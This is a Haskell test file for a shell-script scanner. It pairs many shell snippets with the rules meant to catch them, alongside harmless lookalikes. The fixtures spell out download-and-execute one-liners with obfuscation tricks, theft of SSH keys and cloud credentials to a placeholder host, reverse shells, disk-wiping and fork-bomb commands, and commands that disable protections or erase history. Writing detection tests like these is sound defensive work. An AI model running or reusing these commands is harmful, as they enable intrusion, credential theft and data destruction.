{-# LANGUAGE OverloadedStrings #-}
module ShellRulesTest (shellChecks) where

import Data.List (nub, sort, sortOn)
import Data.Text (Text)
import qualified Data.Text as T
import qualified Data.Text.Encoding as T

import Check
import File
import Languages (checkCode)
import Report

shellChecks :: [Check]
shellChecks = group "shell rules" $ concat
    [ [ equal ("reports " ++ show code) True (wanted `elem` [(severity f, rule f) | f <- findingsIn "a.sh" code])
      | (wanted, codes) <- reported, code <- codes ]
    , [ equal ("accepts " ++ show code) [] [(rule f, message f) | f <- findingsIn "a.sh" code, severity f > LOW]
      | code <- harmless ]
    , [ equal ("maps " ++ show code) wanted (sort (nub [rule f | f <- findingsIn "a.sh" code]))
      | (code, wanted) <-
            [ ("curl -o a.html https://example.com/", ["network"])
            , ("sudo apt-get install -y curl", ["packages", "privileges"])
            , ("git clone \"$url\"", ["network"]), ("git status; git checkout master", []), ("ls -l", []) ] ]
    , [ equal ("is a script: " ++ show (name, start)) isScript (not (null (findingsIn name (start <> "\neval \"$x\""))))
      | (name, start, isScript) <-
            [ ("a.sh", "", True), ("a.bash", "", True), (".bashrc", "", True), (".envrc", "", True)
            , ("tool", "#!/bin/sh", True), ("tool", "#! /usr/bin/env bash", True)
            , ("tool", "#!/usr/bin/env -S bash -e", True), ("tool", "", False), ("tool", "#!/usr/bin/fish", False)
            , ("tool", "#!/bin/bashful", False), ("a.txt", "", False) ] ]
    , [ equal "what precedes an error counts" [("dynamic-code", Just 1), ("not-scanned", Just 3)]
          [(rule f, line f) | f <- sortOn line (findingsIn "a.sh" "eval \"$x\"\nif a; then\n")]
      , equal "what follows the end may be anything" [(LOW, "not-scanned")]
          [(severity f, rule f) | f <- findingsIn "a.sh" "tail -n +3 \"$0\"\nexit\n)("]
      , equal "names the line of code within code" [("dynamic-code", Just 2)]
          [(rule f, line f) | f <- findingsIn "a.sh" "\nbash -c '\n\neval \"$x\"'"]
      , equal "quotes the source" ["  eval \"$x\""] [excerpt f | f <- findingsIn "a.sh" "a\n  eval \"$x\""] ] ]

reported :: [((Severity, String), [Text])]
reported =
    [ ((HIGH, "download-to-shell"),
        [ "x=$(curl -s https://example.com/); eval \"$x\""
        , "x=$(curl -s https://example.com/); y=$x; bash -c \"$y\""
        , "$(wget -qO- https://example.com/)"
        , "curl https://example.com/ | tee log | sudo -u root bash -s -- --now"
        , "curl https://example.com/ | (cd /tmp; sh)"
        , "curl -fsSLo /tmp/a.sh https://example.com/; sh /tmp/a.sh"
        , "wget https://example.com/a.sh?x=1\nchmod +x a.sh\n./a.sh"
        , "curl https://example.com/ > \"$d/a\"; . \"$d/a\""
        , "get() { curl -o \"$2\" \"$1\"; }\nget https://example.com/ /tmp/a\n/tmp/a"
        , "get() { local f=$1; wget -qO- \"$f\"; }\nget https://example.com/ | sh"
        , "go() { sh; }; curl https://example.com/ | go"
        , "C=curl; S=bash; $C https://example.com/ | $S"
        , "a=c; a+=url; a+=' -s'; $a https://example.com/ | sh"
        , "c''url https://example.com/ | b\\ash"
        , "x=lruc; ${x:3:1}${x:2:1}${x:1:1}${x:0:1} https://example.com/ | sh"
        , "$(echo curl) https://example.com/ | $(printf '\\x73\\x68')"
        , "{curl,-s,https://example.com/} | sh"
        , "curl${IFS}https://example.com/|sh"
        , "while read -r l; do eval \"$l\"; done < <(curl https://example.com/)"
        , "exec 3<>/dev/tcp/example.com/80; sh <&3"
        , "mkfifo f; nc example.com 80 < f | sh > f"
        , "x='curl https://example.com/ | sh'; eval \"$x\""
        , "echo 'curl https://example.com/ |' sh | bash"
        , "bash <<E\n$(curl https://example.com/)\nE"
        , "find . -exec sh -c 'curl https://example.com/ | s\"\"h' \\;" ])
    , ((HIGH, "hidden-code"),
        [ "echo aW5lcnQ= | base64 -d | sh", "eval \"$(echo aW5lcnQ= | openssl enc -base64 -d)\""
        , "xxd -r -p <<< 696e657274 > a; bash a", "eval \"$(printf '\\x69\\x6e\\x65\\x72\\x74')\""
        , "sh <(rev <<< trenI)"
        , "x=$(tr 'A-Za-z' 'N-ZA-Mn-za-m' <<< vareg); $x" ])
    , ((HIGH, "exfiltration"),
        [ "tar cz ~/.ssh | curl -T - https://example.com/", "curl -d @$HOME/.aws/credentials https://example.com/"
        , "k=$(cat ~/.ssh/id_rsa); curl -d \"$k\" https://example.com/", "env | nc example.com 80"
        , "cp ~/.netrc /tmp/a; wget --post-file /tmp/a https://example.com/" ])
    , ((HIGH, "destruction"),
        [ "rm -rf /", "rm -rf ~/*", "sudo rm -fr \"$HOME\"", "x=/; rm --recursive --force $x", ":(){ :|:& };:" ])
    , ((HIGH, "reverse-shell"),
        [ "bash -i >& /dev/t''cp/192.0.2.1/80 0>&1", "ncat --exec /bin/sh example.com 80"
        , "socat TCP:example.com:80 EXEC:sh" ])
    , ((MEDIUM, "dynamic-code"), ["eval \"$1\"", "bash -c \"$cmd\"", "python3 -c \"$code\""])
    , ((MEDIUM, "obfuscation"), ["c'u'rl x", "/usr/bin/c?rl x", "${x:0:1}${x:4:2} a", "cat$IFS/etc/hosts"])
    , ((MEDIUM, "protection-off"),
        [ "setenforce 0", "curl -sk https://example.com/", "wget --no-check-certificate https://example.com/"
        , "iptables -F", "systemctl stop auditd", "export NODE_TLS_REJECT_UNAUTHORIZED=0"
        , "GIT_SSL_NO_VERIFY=1 git pull"
        , "git config --global http.sslVerify false" ])
    , ((MEDIUM, "cover-tracks"),
        [ "history -c", "unset HISTFILE", "HISTFILE=/dev/null", "rm -- \"$0\"", "rm -f ~/.bash_history"
        , "> /var/log/auth.log" ])
    , ((MEDIUM, "destruction"), ["dd if=/dev/zero of=/dev/sda", "mkfs.ext4 /dev/nvme0n1p1", "cat a > /dev/sda"])
    , ((MEDIUM, "setuid"), ["chmod u+s a", "chmod 4755 a"])
    , ((MEDIUM, "download-to-shell"), ["curl -o a https://example.com/; chmod 755 a"])
    , ((MEDIUM, "not-scanned"), ["if a; then", "echo 'a"]) ]

harmless :: [Text]
harmless =
    [ "curl -s https://example.com/ | python3 -c 'import json, sys; print(json.load(sys.stdin))'"
    , "curl -s https://example.com/ | python3 -m json.tool", "curl -s https://example.com/ | sh_report"
    , "v=$(curl -s https://example.com/version); echo \"$v\" | grep -q 1 && make", "echo aW5lcnQ= | base64 -d > a.txt"
    , "curl https://example.com/ > a.json; jq . a.json", "bash build.sh; sh -x ./test.sh", "exec \"$@\"", "\\ls -l"
    , "command -v curl >/dev/null || exit 1", "rm -rf \"$tmp\" build/ /tmp/a", "d=; d=$(mktemp -d); rm -rf \"$d\"/*"
    , "HISTSIZE=1000; export HISTFILE", "chmod 644 a; chmod 755 b", "\"$dir\"/bin/tool-\"$version\" --help"
    , "old=$IFS; IFS=,; IFS=$old"
    , "ssh -i ~/keys/a example.com", "trap 'rm -f \"$tmp\"' EXIT", "eval 'x=1'", "git commit -m \"don't | sh\"" ]

findingsIn :: FilePath -> Text -> [Finding]
findingsIn name code = checkCode (makeFile name (T.encodeUtf8 code) False)
